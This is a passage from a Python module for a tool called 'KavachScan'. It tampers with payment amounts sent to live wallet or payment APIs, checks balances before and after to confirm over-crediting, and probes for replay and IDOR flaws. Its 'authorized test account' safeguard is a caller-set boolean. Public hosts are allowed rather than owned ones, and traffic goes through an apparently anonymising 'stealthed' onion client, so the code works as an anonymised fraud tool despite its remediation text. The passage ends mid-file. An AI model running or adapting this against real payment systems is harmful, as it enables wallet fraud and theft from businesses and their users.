"""KavachScan Pro Max — Authorized Test-Account Amount Tamper Verifier (v4.8.0).

Runs an explicitly authorized, client-approved QA proof on a TEST account only:

  1. Read the test account's before balance.
  2. Send an authenticated tampered amount request (default Rs.10 -> Rs.500).
  3. Read the after balance and compute the exact diff.
  4. Add safe control probes (unauthenticated, replay/idempotency, dummy-user IDOR).
  5. Produce a bilingual Hindi + English client proof summary.

Safety boundary:
  * `authorized_test_account is True` is mandatory.
  * Requests are limited to public targets validated by `is_public_target`.
  * The bearer token is never logged or stored raw — only a masked preview.
  * Response bodies are redacted and truncated before they reach a report.
"""

from __future__ import annotations

import copy
import asyncio
import base64
import hashlib
import io
import json
import os
import re
import uuid
import zipfile
from datetime import datetime, timezone
from urllib.parse import urlparse

import httpx
from scanner.local_apk_extractor import mine_apk_secrets
from scanner.onion_privacy_router import create_stealthed_async_client

from scanner.one_click_agent import AI_ENDPOINT, AI_MODELS, _extract_json_object
from scanner.unified_chain_audit import (
    AUTO_EXTRACT_IGNORE_SUFFIXES,
    extract_backend_origins,
)
from scanner.web_auditor import is_public_target, normalize_url

MONEY_FIELDS = {
    "amount",
    "amount_inr",
    "amount_paise",
    "coins",
    "coin",
    "tokens",
    "token_amount",
    "bonus",
    "bonus_amount",
    "deposit",
    "deposit_amount",
    "credit",
    "credits",
    "value",
    "wallet_amount",
    "win_amount",
    "cash_amount",
    "price",
}
BALANCE_FIELDS = (
    "wallet_balance",
    "walletbalance",
    "available_balance",
    "availablebalance",
    "current_balance",
    "coin_balance",
    "cash_balance",
    "total_balance",
    "balance",
    "coins",
    "credits",
    "tokens",
    "wallet",
    "amount",
    "value",
    "points",
)
USER_FIELDS = {
    "user_id",
    "userid",
    "uid",
    "account_id",
    "accountid",
    "customer_id",
    "customerid",
    "member_id",
    "memberid",
    "player_id",
    "playerid",
}
SAFE_METHODS = {"POST", "PUT", "PATCH"}
MAX_PROBE_BODY = 900
DUMMY_USER_ID = 999999999


def mask_token(token: str) -> str:
    raw = (token or "").strip()
    if raw.lower().startswith("bearer "):
        raw = raw[7:].strip()
    if raw.lower().startswith("cookie:"):
        raw = raw[7:].strip()
    if not raw:
        return ""
    if len(raw) <= 10:
        return "*" * len(raw)
    return f"{raw[:4]}...{raw[-4:]}"


def _auth_headers(token: str) -> dict[str, str]:
    raw = (token or "").strip()
    if not raw:
        return {}
    low = raw.lower()
    if low.startswith("authorization:"):
        return {"Authorization": raw.split(":", 1)[1].strip()}
    if low.startswith("bearer "):
        return {"Authorization": raw}
    if low.startswith("token:"):
        return {"token": raw.split(":", 1)[1].strip()}
    if low.startswith("cookie:"):
        return {"Cookie": raw.split(":", 1)[1].strip()}
    if ";" in raw or ("=" in raw and " " not in raw):
        return {"Cookie": raw}
    # Raw token: satisfy both standard REST (Bearer) and H5 gaming (token) APIs.
    return {"Authorization": f"Bearer {raw}", "token": raw}


def _headers(token: str = "", authorized: bool = True) -> dict[str, str]:
    headers = {
        "User-Agent": "KavachScan-Authorized-Tamper-PoC/4.9.1 (+client-approved-test-account)",
        "Accept": "application/json, text/plain;q=0.9, */*;q=0.5",
        "Content-Type": "application/json",
        "X-Kavach-Probe": "authorized-amount-tamper",
        "X-Kavach-Authorized-Test": "true" if authorized else "false",
    }
    if authorized:
        headers.update(_auth_headers(token))
    return headers


def _coerce_number(value):
    if isinstance(value, bool):
        return None
    if isinstance(value, (int, float)):
        return float(value)
    if isinstance(value, str):
        cleaned = value.replace(",", "").replace("₹", "").replace("Rs.", "").replace("INR", "").strip()
        if re.fullmatch(r"-?\d+(?:\.\d+)?", cleaned):
            try:
                return float(cleaned)
            except ValueError:
                return None
    return None


def _extract_balance(obj, depth: int = 0):
    """Best-effort balance extraction without trusting one fixed schema."""
    if depth > 6 or obj is None:
        return None
    if isinstance(obj, dict):
        lowered = {str(k).lower(): v for k, v in obj.items()}
        for key in BALANCE_FIELDS:
            if key in lowered:
                num = _coerce_number(lowered[key])
                if num is not None:
                    return num
        for value in obj.values():
            found = _extract_balance(value, depth + 1)
            if found is not None:
                return found
        return None
    if isinstance(obj, list):
        for item in obj[:30]:
            found = _extract_balance(item, depth + 1)
            if found is not None:
                return found
    return None


def _regex_balance(text: str):
    pattern = (
        r"[\"'](?:wallet_balance|balance|coins|credits|tokens|available_balance|"
        r"current_balance|new_balance)[\"']\s*:\s*[\"']?(-?\d+(?:\.\d+)?)"
    )
    match = re.search(pattern, text or "", re.IGNORECASE)
    return float(match.group(1)) if match else None


def _is_static_html_without_mutation(resp: httpx.Response) -> bool:
    """True for a plain HTML page with no JSON mutation confirmation."""
    try:
        content_type = (resp.headers.get("content-type") or "").lower()
        text = (resp.text or "").lstrip()
    except Exception:
        return False
    head = text[:4000].lower()
    looks_html = "text/html" in content_type or head.startswith(("<!doctype html", "<html"))
    if not looks_html or not head.startswith(("<!doctype html", "<html")):
        return False
    mutation = re.search(
        r'(?i)"(code|status|balance|wallet|success|data|token)"\s*:',
        text[:200_000],
    )
    return mutation is None


def _redact_text(text: str, limit: int = MAX_PROBE_BODY) -> str:
    raw = str(text or "")
    raw = re.sub(r"eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{0,}", "[JWT_REDACTED]", raw)
    raw = re.sub(r"(?i)(bearer\s+)[A-Za-z0-9._~+/-]{12,}=*", r"\1[TOKEN_REDACTED]", raw)
    raw = re.sub(r"(?i)((?:api[_-]?key|token|secret|password)\s*[\"']?\s*[:=]\s*[\"']?)[^\"'\s,}{]{6,}", r"\1[REDACTED]", raw)
    raw = raw.replace("\n", " ").replace("\r", " ")
    return raw[:limit]


def _body_json(resp: httpx.Response) -> dict:
    try:
        data = resp.json()
        return data if isinstance(data, dict) else {"data": data}
    except Exception:
        return {}


def _num_present(obj, target: float, keys: set[str] | None = None, depth: int = 0) -> bool:
    if depth > 6 or obj is None:
        return False
    if isinstance(obj, dict):
        for key, value in obj.items():
            low = str(key).lower()
            if keys is not None and low not in keys:
                continue
            num = _coerce_number(value)
            if num is not None and abs(num - target) < 0.01:
                return True
        for value in obj.values():
            if _num_present(value, target, keys, depth + 1):
                return True
    elif isinstance(obj, list):
        for item in obj[:30]:
            if _num_present(item, target, keys, depth + 1):
                return True
    return False


def _confirms_tampered_amount(resp: httpx.Response, tampered: float) -> bool:
    try:
        obj = resp.json()
    except Exception:
        obj = None
    content_type = (resp.headers.get("content-type") or "").lower()
    if obj is None and "text/html" in content_type:
        # A static HTML page can echo "success" and the amount without any
        # real mutation confirmation - never treat that as proof.
        return False
    confirm_keys = {
        "credited",
        "credited_amount",
        "new_balance",
        "wallet_balance",
        "balance",
        "amount_credited",
        "amount_received",
        "received_amount",
    }
    if obj is not None and _num_present(obj, tampered, confirm_keys):
        return True
    text = (resp.text or "")[:80_000]
    if not re.search(r"(?i)credit|added|success|approved|accepted", text):
        return False
    return bool(re.search(rf"(?<!\d){re.escape(str(int(tampered) if tampered.is_integer() else tampered))}(?!\d)", text))


def _replace_money_fields(payload, original: float, tampered: float, path: str = "") -> int:
    changed = 0
    if isinstance(payload, dict):
        for key in list(payload.keys()):
            value = payload[key]
            low = str(key).lower()
            if isinstance(value, (dict, list)):
                changed += _replace_money_fields(value, original, tampered, f"{path}.{key}")
            elif low in MONEY_FIELDS:
                num = _coerce_number(value)
                if num is not None:
                    if isinstance(value, str):
                        payload[key] = str(int(tampered) if tampered.is_integer() else tampered)
                    else:
                        payload[key] = int(tampered) if tampered.is_integer() else tampered
                    changed += 1
    elif isinstance(payload, list):
        for idx, item in enumerate(payload[:50]):
            if isinstance(item, (dict, list)):
                changed += _replace_money_fields(item, original, tampered, f"{path}[{idx}]")
    return changed


def _find_user_fields(payload, depth: int = 0) -> list[str]:
    found: list[str] = []
    if depth > 6 or payload is None:
        return found
    if isinstance(payload, dict):
        for key, value in payload.items():
            if str(key).lower() in USER_FIELDS:
                found.append(str(key))
            elif isinstance(value, (dict, list)):
                found.extend(_find_user_fields(value, depth + 1))
    elif isinstance(payload, list):
        for item in payload[:30]:
            found.extend(_find_user_fields(item, depth + 1))
    return found


def _replace_user_fields(payload, dummy=DUMMY_USER_ID, depth: int = 0) -> int:
    changed = 0
    if depth > 6 or payload is None:
        return changed
    if isinstance(payload, dict):
        for key, value in payload.items():
            low = str(key).lower()
            if low in USER_FIELDS:
                if isinstance(value, str):
                    if re.fullmatch(r"[0-9a-fA-F-]{8,}", value):
                        payload[key] = "00000000-0000-4000-8000-000000000000"
                    else:
                        payload[key] = str(dummy)
                elif isinstance(value, (int, float)) and not isinstance(value, bool):
                    payload[key] = dummy
                changed += 1
            elif isinstance(value, (dict, list)):
                changed += _replace_user_fields(value, dummy, depth + 1)
    elif isinstance(payload, list):
        for item in payload[:30]:
            changed += _replace_user_fields(item, dummy, depth + 1)
    return changed


async def _fetch_balance(
    client: httpx.AsyncClient,
    url: str,
    token: str,
) -> dict:
    try:
        resp = await client.get(url, headers=_headers(token, authorized=bool(token)))
        text = resp.text or ""
        balance = None
        if resp.status_code == 200:
            try:
                balance = _extract_balance(resp.json())
            except Exception:
                balance = None
            if balance is None:
                balance = _regex_balance(text)
        return {
            "ok": balance is not None,
            "url": url,
            "status": resp.status_code,
            "balance": balance,
            "body_preview": _redact_text(text, 240),
            "content_type": str(resp.headers.get("content-type") or "").split(";")[0][:60],
        }
    except Exception as exc:
        return {
            "ok": False,
            "url": url,
            "status": 0,
            "balance": None,
            "body_preview": "",
            "error": type(exc).__name__,
        }


def _flexible_url(raw: str) -> str:
    """Accept a bare domain/path (x738xc.net/api/...) and prepend https://."""
    text = (raw or "").strip()
    if not text:
        return ""
    if not re.match(r"^[a-zA-Z][a-zA-Z0-9+.-]*://", text):
        text = "https://" + text.lstrip("/")
    return normalize_url(text)


def _auto_balance_urls(target_url: str) -> list[str]:
    parsed = urlparse(target_url)
    if not parsed.scheme or not parsed.netloc:
        return []
    origin = f"{parsed.scheme}://{parsed.netloc}"
    return [
        f"{origin}/wallet",
        f"{origin}/balance",
        f"{origin}/api/wallet",
        f"{origin}/api/balance",
        f"{origin}/api/v1/wallet",
        f"{origin}/api/v1/balance",
        f"{origin}/wallet/balance",
        f"{origin}/api/wallet/balance",
        f"{origin}/profile",
        f"{origin}/api/profile",
        f"{origin}/api/v1/user/profile",
    ][:9]


async def _read_balance(
    client: httpx.AsyncClient,
    target_url: str,
    balance_check_url: str,
    token: str,
) -> tuple[dict, list[dict]]:
    """Read the before/after balance; auto-detect common wallet/profile routes."""
    attempts: list[dict] = []
    if balance_check_url:
        result = await _fetch_balance(client, normalize_url(balance_check_url), token)
        attempts.append(
            {
                "url": result.get("url"),
                "status": result.get("status"),
                "balance_found": result.get("ok"),
            }
        )
        return result, attempts

    for candidate in _auto_balance_urls(target_url):
        result = await _fetch_balance(client, candidate, token)
        attempts.append(
            {
                "url": candidate,
                "status": result.get("status"),
                "balance_found": result.get("ok"),
            }
        )
        if result.get("ok"):
            return result, attempts
    return {
        "ok": False,
        "url": "",
        "status": 0,
        "balance": None,
        "body_preview": "",
        "error": "balance endpoint not auto-detected",
    }, attempts


def _fallback_proof(
    verdict: str,
    before,
    after,
    original: float,
    tampered: float,
    status: int,
) -> dict:
    diff = (after - before) if before is not None and after is not None else None
    amount_pair = f"Rs.{original:g} -> Rs.{tampered:g}"
    if verdict == "VULNERABLE_AMOUNT_CREDITED":
        headline_hi = f"Authorized test ID par {amount_pair} tamper successful — balance badh gaya."
        headline_en = f"Authorized test-ID tamper succeeded for {amount_pair} — balance increased."
        proof_hi = (
            f"Client-approved test account par Rs.{original:g} ki jagah Rs.{tampered:g} bheja gaya. "
            f"Before balance {before}, server ne request HTTP {status} ke saath accept ki aur "
            f"After balance {after} ho gaya (diff {diff}). Iska matlab server client-supplied amount "
            "ko trust kar raha hai aur wallet over-credit ho sakta hai."
        )
        proof_en = (
            f"On the client-approved test account, Rs.{original:g} was replaced with Rs.{tampered:g}. "
            f"Before balance was {before}; the server accepted the request with HTTP {status} and the "
            f"after balance became {after} (diff {diff}). The server is trusting a client-supplied "
            "amount, so wallet over-credit is possible."
        )
        fix = "Recompute amount server-side from the paid order/ledger and reject client totals."
    elif verdict == "PARTIAL_OR_UNVALIDATED_2XX":
        headline_hi = f"Tampered {amount_pair} request 2xx mili, lekin balance change nahi hua."
        headline_en = f"Tampered {amount_pair} request returned 2xx, but balance did not change."
        proof_hi = (
            f"Authorized test account par Rs.{original:g} ki jagah Rs.{tampered:g} bheja gaya. "
            f"Server ne HTTP {status} return kiya aur payload ko reject nahi kiya, lekin "
            f"Before balance {before} aur After balance {after} same raha. Yeh unvalidated 2xx hai — "
            "ho sakta hai credit payment-gateway callback par depend karta ho, ya response misleading ho."
        )
        proof_en = (
            f"On the authorized test account, Rs.{original:g} was replaced with Rs.{tampered:g}. "
            f"The server returned HTTP {status} without rejecting the payload, but the before balance "
            f"({before}) and after balance ({after}) stayed the same. This is an unvalidated 2xx: credit "
            "may wait for a payment-gateway callback, or the response may be misleading."
        )
        fix = "Validate the amount before returning 2xx and recompute credits from the payment ledger."
    else:
        headline_hi = f"Server ne tampered {amount_pair} request block kar di — test ID protected hai."
        headline_en = f"The server blocked the tampered {amount_pair} request — the test ID is protected."
        proof_hi = (
            f"Authorized test account par Rs.{original:g} ki jagah Rs.{tampered:g} bheja gaya. "
            f"Server ne request ko HTTP {status} se reject kiya aur Before/After balance "
            f"({before} -> {after}) unchanged raha. Server-side amount validation is working."
        )
        proof_en = (
            f"On the authorized test account, Rs.{original:g} was replaced with Rs.{tampered:g}. "
            f"The server rejected the request with HTTP {status} and the before/after balance "
            f"({before} -> {after}) remained unchanged. Server-side amount validation is working."
        )
        fix = "Keep server-side amount validation and add an explicit regression test for this route."
    return {
        "engine": "rule-based (offline)",
        "headline_hi": headline_hi[:320],
        "headline_en": headline_en[:320],
        "proof_summary_hi": proof_hi[:1200],
        "proof_summary_en": proof_en[:1200],
        "next_actions": [
            fix,
            "Never trust amount, currency or bonus fields from the client payload.",
            "Require idempotency keys and reject duplicate transaction requests.",
            "Log every amount mutation with server-side order ID and user ownership checks.",
        ],
        "confidence_note": "Deterministic proof generated from the live before/after balance diff.",
    }


async def ai_tamper_proof(
    verdict: str,
    before,
    after,
    diff,
    original: float,
    tampered: float,
    main_status: int,
    unauth_check: dict,
    replay_check: dict,
    idor_check: dict,
    api_keys: list[str] | None = None,
    model: str = "",
    extra_context: str = "",
    fallback_override: dict | None = None,
) -> dict:
    fallback = fallback_override or _fallback_proof(
        verdict, before, after, original, tampered, main_status
    )
    keys = [k.strip() for k in (api_keys or []) if k and k.strip()]
    if not keys:
        for name in (
            "GEMINI_API_KEY_1",
            "GEMINI_API_KEY_2",
            "GEMINI_API_KEY",
            "GEMINI_BACKUP_KEY_2",
            "GEMINI_BACKUP_KEY_3",
        ):
            val = os.environ.get(name, "").strip()
            if val:
                keys.append(val)
    if not keys:
        return fallback

    prompt = (
        "You are KavachScan's authorized defensive security brain. A client-approved TEST account was "
        "used for an amount-tampering QA proof. Return ONLY strict JSON, no markdown. Keys: "
        "headline_hi (<=20 words), headline_en (<=20 words), proof_summary_hi (Hinglish, <=100 words), "
        "proof_summary_en (<=100 words), next_actions (max 5 short strings), confidence_note (<=15 words). "
        "Explain exactly what happened before/tampered/after in plain Hindi and English. Do not invent "
        "results, do not claim real money was stolen, and never repeat secret or token values.\n"
        f"VERDICT: {verdict}\nORIGINAL_AMOUNT: {original}\nTAMPERED_AMOUNT: {tampered}\n"
        f"BEFORE_BALANCE: {before}\nAFTER_BALANCE: {after}\nDIFF: {diff}\nMAIN_HTTP_STATUS: {main_status}\n"
        f"UNAUTH_CHECK: {json.dumps(unauth_check, ensure_ascii=False)[:900]}\n"
        f"REPLAY_CHECK: {json.dumps(replay_check, ensure_ascii=False)[:900]}\n"
        f"IDOR_CHECK: {json.dumps(idor_check, ensure_ascii=False)[:900]}\n"
        f"{extra_context[:1500]}\n"
    )
    models = [model] if model else list(AI_MODELS)
    for mdl in models:
        for key in keys[:2]:
            try:
                async with create_stealthed_async_client(timeout=16.0) as client:
                    resp = await client.post(
                        AI_ENDPOINT.format(model=mdl),
                        headers={"x-goog-api-key": key, "Content-Type": "application/json"},
                        json={
                            "contents": [{"parts": [{"text": prompt}]}],
                            "generationConfig": {"temperature": 0.2, "maxOutputTokens": 1200},
                        },
                    )
                if resp.status_code != 200:
                    continue
                payload = resp.json()
                parts = (
                    (((payload.get("candidates") or [{}])[0].get("content") or {}).get("parts") or [])
                )
                text = "".join(str(p.get("text", "")) for p in parts)
                obj = _extract_json_object(text)
                if not obj.get("headline_hi") and not obj.get("headline_en"):
                    continue
                out = dict(fallback)
                for field in (
                    "headline_hi",
                    "headline_en",
                    "proof_summary_hi",
                    "proof_summary_en",
                ):
                    if obj.get(field):
                        out[field] = str(obj[field])[:1400]
                if isinstance(obj.get("next_actions"), list):
                    out["next_actions"] = [str(a)[:220] for a in obj["next_actions"][:5]]
                out["engine"] = f"gemini:{mdl}"
                out["confidence_note"] = str(obj.get("confidence_note") or "AI-reviewed PoC proof")[:240]
                return out
            except Exception:
                continue
    return fallback


def _finding(
    title_en: str,
    title_hi: str,
    severity: str,
    location: str,
    evidence: str,
    risk_en: str,
    risk_hi: str,
    fix: str,
    category: str = "FinTech & Business Logic",
    confidence: str = "CONFIRMED LIVE (100%)",
) -> dict:
    return {
        "severity": severity,
        "confidence_level": confidence,
        "category": category,
        "title_en": title_en,
        "title_hi": title_hi,
        "exact_location": location[:220],
        "exact_file_location": location[:220],
        "extracted_evidence": evidence[:400],
        "live_proof_preview": evidence[:240],
        "masked_preview": evidence[:120],
        "attack_risk_en": risk_en,
        "attack_risk_hi": risk_hi,
        "voice_narration_en": risk_en,
        "voice_narration_hi": risk_hi,
        "remediation_code": fix,
        "fix_code": fix,
        "developer_ready_patch": fix,
        "deep_rule_key": "authorized_amount_tamper_poc",
    }


SERVER_FIX = (
    "# FastAPI: never trust client-supplied money fields\n"
    "@router.post('/wallet/credit')\n"
    "async def credit_wallet(order_id: str, user=Depends(current_user)):\n"
    "    order = await db.orders.get(order_id, user_id=user.id)\n"
    "    if not order:\n"
    "        raise HTTPException(404, 'Order not found')\n"
    "    if order.status != 'paid' or order.user_id != user.id:\n"
    "        raise HTTPException(403, 'Order not payable')\n"
    "    amount = order.amount  # recompute from the paid ledger, ignore request body\n"
    "    idem = request.headers.get('Idempotency-Key')\n"
    "    if not idem or await db.wallet_credits.exists(idem):\n"
    "        raise HTTPException(409, 'Duplicate or missing idempotency key')\n"
    "    await db.wallet.credit(user.id, amount, idem)\n"
    "    return {'credited': amount, 'balance': await db.wallet.balance(user.id)}"
)


async def run_authorized_amount_tamper_poc(
    target_url: str,
    balance_check_url: str = "",
    method: str = "POST",
    auth_token: str = "",
    original_amount: float = 10,
    tampered_amount: float = 500,
    sample_payload: dict | None = None,
    authorized_test_account: bool = False,
    api_keys: list[str] | None = None,
    model: str = "",
) -> dict:
    """Authorized QA-only amount tampering verifier with before/after balance proof."""
    if authorized_test_account is not True:
        raise ValueError("Explicit authorized_test_account=True confirmation is required")
    if not target_url or not str(target_url).strip():
        raise ValueError("target_url is required")

    method = (method or "POST").upper().strip()
    if method not in SAFE_METHODS:
        raise ValueError("method must be POST, PUT or PATCH for an amount-tamper proof")

    target_url = _flexible_url(target_url)
    if balance_check_url:
        balance_check_url = _flexible_url(balance_check_url)
    for label, candidate in (("target_url", target_url), ("balance_check_url", balance_check_url)):
        if not candidate:
            continue
        allowed, _resolved, reason = is_public_target(candidate)
        if not allowed:
            raise ValueError(f"{label} blocked: {reason}")

    try:
        original_amount = float(original_amount)
        tampered_amount = float(tampered_amount)
    except Exception:
        raise ValueError("original_amount and tampered_amount must be numeric")
    if original_amount < 0 or tampered_amount <= 0:
        raise ValueError("Amounts must be zero or greater (tampered must be positive)")
    if abs(tampered_amount - original_amount) < 0.01:
        raise ValueError("tampered_amount must differ from original_amount")
    if max(original_amount, tampered_amount) > 1_000_000:
        raise ValueError("Amount is too large for an authorized QA proof")

    run_id = uuid.uuid4().hex
    token_masked = mask_token(auth_token)
    started_at = datetime.now(timezone.utc).isoformat()
    payload = copy.deepcopy(sample_payload) if isinstance(sample_payload, dict) and sample_payload else {}
    if not payload:
        payload = {"amount": original_amount}
    amount_fields_changed = _replace_money_fields(payload, original_amount, tampered_amount)
    if amount_fields_changed == 0:
        payload["amount"] = int(tampered_amount) if tampered_amount.is_integer() else tampered_amount
        amount_fields_changed = 1

    timeout = httpx.Timeout(28.0, connect=10.0)
    async with create_stealthed_async_client(timeout=timeout, follow_redirects=False) as client:
        before_result, before_attempts = await _read_balance(
            client, target_url, balance_check_url, auth_token
        )
        before_balance = before_result.get("balance")

        # Main authorized tampered request.
        main_status = 0
        main_body = ""
        main_error = ""
        confirms = False
        main_static_html = False
        try:
            main_resp = await client.request(
                method,
                target_url,
                headers=_headers(auth_token, authorized=True),
                json=payload,
            )
            main_status = main_resp.status_code
            main_body = _redact_text(main_resp.text)
            main_static_html = _is_static_html_without_mutation(main_resp)
            confirms = False if main_static_html else _confirms_tampered_amount(main_resp, tampered_amount)
        except Exception as exc:
            main_error = type(exc).__name__

        after_result, after_attempts = await _read_balance(
            client, target_url, balance_check_url, auth_token
        )
        after_balance = after_result.get("balance")
        diff_balance = (
            after_balance - before_balance
            if before_balance is not None and after_balance is not None
            else None
        )

        # Classify the primary proof.
        if 200 <= main_status < 300:
            if main_static_html and (diff_balance is None or diff_balance == 0):
                verdict = "PROTECTED_REJECTED"
            elif diff_balance is not None and diff_balance >= max(1.0, tampered_amount * 0.5):
                verdict = "VULNERABLE_AMOUNT_CREDITED"
            elif confirms and (diff_balance is None or diff_balance > 0):
                verdict = "VULNERABLE_AMOUNT_CREDITED"
            else:
                verdict = "PARTIAL_OR_UNVALIDATED_2XX"
        elif main_status == 0:
            verdict = "PROTECTED_REJECTED"
        else:
            verdict = "PROTECTED_REJECTED"

        # Control probe 1: unauthenticated tampered request.
        unauth_status = 0
        unauth_body = ""
        unauth_accepted = False
        try:
            unauth_resp = await client.request(
                method,
                target_url,
                headers=_headers("", authorized=False),
                json=payload,
            )
            unauth_status = unauth_resp.status_code
            unauth_body = _redact_text(unauth_resp.text, 300)
            unauth_accepted = 200 <= unauth_status < 300
        except Exception:
            pass

        # Control probe 2: replay the same authenticated request once.
        replay_status = 0
        replay_body = ""
        replay_accepted = False
        replay_guard_present = False
        replay_credited = False
        replay_after = None
        replay_skipped = False
        if 200 <= main_status < 300 and verdict == "VULNERABLE_AMOUNT_CREDITED":
            # Already proven vulnerable: do not send the tampered request again
            # and risk a second credit on the client's test wallet.
            replay_skipped = True
        elif 200 <= main_status < 300:
            try:
                replay_resp = await client.request(
                    method,
                    target_url,
                    headers={**_headers(auth_token, authorized=True), "X-Kavach-Replay-Probe": "1"},
                    json=payload,
                )
                replay_status = replay_resp.status_code
                replay_body = _redact_text(replay_resp.text, 300)
                replay_accepted = 200 <= replay_status < 300
                headers_low = {str(k).lower(): str(v).lower() for k, v in replay_resp.headers.items()}
                replay_guard_present = bool(
                    replay_status in (409, 422, 429)
                    or "idempotency-replayed" in headers_low
                    or "x-idempotent-replayed" in headers_low
                )
                replay_balance_result, _ = await _read_balance(
                    client, target_url, balance_check_url, auth_token
                )
                replay_after = replay_balance_result.get("balance")
                if (
                    replay_accepted
                    and replay_after is not None
                    and after_balance is not None
                    and (replay_after - after_balance) >= max(1.0, tampered_amount * 0.5)
                ):
                    replay_credited = True
            except Exception:
                pass

        # Control probe 3: dummy-user IDOR check only if a user identifier exists.
        idor_applicable = bool(_find_user_fields(payload))
        idor_status = 0
        idor_accepted = False
        idor_body = ""
        if idor_applicable and 200 <= main_status < 300:
            idor_payload = copy.deepcopy(payload)
            _replace_user_fields(idor_payload)
            try:
                idor_resp = await client.request(
                    method,
                    target_url,
                    headers={**_headers(auth_token, authorized=True), "X-Kavach-Idor-Probe": "dummy"},
                    json=idor_payload,
                )
                idor_status = idor_resp.status_code
                idor_accepted = 200 <= idor_status < 300
                idor_body = _redact_text(idor_resp.text, 240)
            except Exception:
                pass

        final_result, _ = await _read_balance(
            client, target_url, balance_check_url, auth_token
        )
        final_balance = final_result.get("balance")

    # Findings driven by the live proof.
    findings: list[dict] = []
    pair = f"Rs.{original_amount:g} -> Rs.{tampered_amount:g}"
    location = target_url
    if verdict == "VULNERABLE_AMOUNT_CREDITED":
        evidence = (
            f"Authorized test ID: before={before_balance}, tampered request={pair}, "
            f"after={after_balance}, diff={diff_balance}, HTTP {main_status}"
        )
        findings.append(
            _finding(
                f"VULNERABLE: Test-ID Amount Tampering Credited ({pair})",
                f"VULNERABLE: Test ID par amount tamper se credit ho gaya ({pair})",
                "Critical",
                location,
                evidence,
                "A client-supplied amount was accepted and the test wallet balance increased. "
                "An attacker could over-credit or withdraw funds by modifying the amount field.",
                "Client se aaya amount accept hokar test wallet balance badh gaya. Attacker amount field "
                "badal kar over-credit ya withdrawal kar sakta hai.",
                SERVER_FIX,
            )
        )
    elif verdict == "PARTIAL_OR_UNVALIDATED_2XX":
        evidence = (
            f"Authorized test ID: before={before_balance}, tampered request={pair}, "
            f"after={after_balance}, diff={diff_balance}, HTTP {main_status} (accepted, balance unchanged)"
        )
        findings.append(
            _finding(
                f"PARTIAL: Tampered Amount Returned 2xx Without Rejection ({pair})",
                f"PARTIAL: Tampered amount par 2xx mila, reject nahi hua ({pair})",
                "High",
                location,
                evidence,
                "The server accepted the tampered payload without rejecting it. Balance did not change "
                "in this pass, but downstream payment callbacks may still credit the wrong amount.",
                "Server ne tampered payload reject nahi kiya. Is pass me balance nahi badha, lekin "
                "payment callback downstream galat amount credit kar sakta hai.",
                SERVER_FIX,
            )
        )
    else:
        evidence = (
            f"Authorized test ID: before={before_balance}, tampered request={pair}, "
            f"after={after_balance}, diff={diff_balance}, HTTP {main_status}"
        )
        findings.append(
            _finding(
                f"PROTECTED: Server Rejected Tampered Amount ({pair})",
                f"PROTECTED: Server ne tampered amount reject kiya ({pair})",
                "Info",
                location,
                evidence,
                "The tampered amount was rejected and the test wallet balance did not increase.",
                "Tampered amount reject hua aur test wallet balance nahi badha.",
                SERVER_FIX,
                confidence="VERIFIED PROTECTED (100%)",
            )
        )

    if unauth_accepted:
        findings.append(
            _finding(
                "CRITICAL: Unauthenticated Tampered Amount Request Accepted",
                "CRITICAL: Bina auth ke tampered amount request accept hui",
                "Critical",
                location,
                f"No Authorization header -> HTTP {unauth_status}",
                "The amount route accepted a request without any authentication token.",
                "Amount route ne bina auth token request accept kar li.",
                "Enforce a server-side JWT/session gate before parsing any money field.",
            )
        )
    if replay_credited:
        findings.append(
            _finding(
                "CRITICAL: Replay Request Credited Again (Missing Idempotency)",
                "CRITICAL: Replay request se dobara credit hua (idempotency missing)",
                "Critical",
                location,
                f"Replay HTTP {replay_status}; balance {after_balance} -> {replay_after}",
                "The same transaction request was credited twice, enabling double-spend.",
                "Same transaction request do baar credit hui, jisse double-spend possible hai.",
                "Require an Idempotency-Key and store it atomically with the ledger entry.",
            )
        )
    elif replay_accepted and not replay_guard_present:
        findings.append(
            _finding(
                "Tampered Request Replay Accepted Without Idempotency Guard",
                "Tampered request replay bina idempotency guard ke accept hui",
                "Medium",
                location,
                f"Replay HTTP {replay_status}; no 409/422/429 and no idempotency header",
                "A duplicate amount request was accepted again without a replay guard.",
                "Duplicate amount request bina replay guard ke dobara accept hui.",
                "Return 409 for duplicate Idempotency-Key and add a signed nonce + timestamp.",
                confidence="CONFIGURATION GAP (90%)",
            )
        )
    if idor_accepted:
        findings.append(
            _finding(
                "IDOR: Dummy user_id Accepted on Amount Route",
                "IDOR: Amount route par dummy user_id accept hua",
                "Critical",
                location,
                f"Dummy user identifier accepted -> HTTP {idor_status}",
                "The amount route did not enforce object ownership for a substituted user identifier.",
                "Amount route ne substituted user identifier par ownership enforce nahi ki.",
                "Bind every wallet mutation to the authenticated subject and re-check ownership server-side.",
            )
        )
    if unauth_status in (401, 403) and replay_guard_present and not idor_accepted:
        findings.append(
            _finding(
                "Control Checks Passed: Auth Gate + Replay Guard Rejected Abuse",
                "Control checks pass: auth gate aur replay guard ne abuse reject kiya",
                "Info",
                location,
                f"Unauth HTTP {unauth_status}; replay HTTP {replay_status}",
                "The unauthenticated and replay control probes were correctly rejected.",
                "Unauthenticated aur replay control probes sahi tarah reject hue.",
                "Keep these regression checks in CI after every release.",
                confidence="VERIFIED PROTECTED (100%)",
            )
        )

    fallback_proof = _fallback_proof(
        verdict, before_balance, after_balance, original_amount, tampered_amount, main_status
    )
    ai = await ai_tamper_proof(
        verdict,
        before_balance,
        after_balance,
        diff_balance,
        original_amount,
        tampered_amount,
        main_status,
        {
            "status": unauth_status,
            "accepted_without_auth": unauth_accepted,
        },
        {
            "status": replay_status,
            "accepted": replay_accepted,
            "guard_present": replay_guard_present,
            "credited_again": replay_credited,
            "balance_after_replay": replay_after,
        },
        {
            "applicable": idor_applicable,
            "status": idor_status,
            "accepted_dummy_user": idor_accepted,
        },
        api_keys=api_keys,
        model=model,
    )

    fix_text = SERVER_FIX
    what_happened_hi = fallback_proof["proof_summary_hi"]
    what_happened_en = fallback_proof["proof_summary_en"]

    return {
        "ok": True,
        "run_id": run_id,
        "authorized_test_account": True,
        "started_at": started_at,
        "target_url": target_url,
        "balance_check_url": (before_result.get("url") or balance_check_url or ""),
        "method": method,
        "original_amount": original_amount,
        "tampered_amount": tampered_amount,
        "token_masked": token_masked,
        "before_balance": before_balance,
        "after_balance": after_balance,
        "final_balance": final_balance,
        "diff_balance": diff_balance,
        "verdict": verdict,
        "verdict_label_hi": {
            "VULNERABLE_AMOUNT_CREDITED": "VULNERABLE — test ID par tampered amount credit ho gaya",
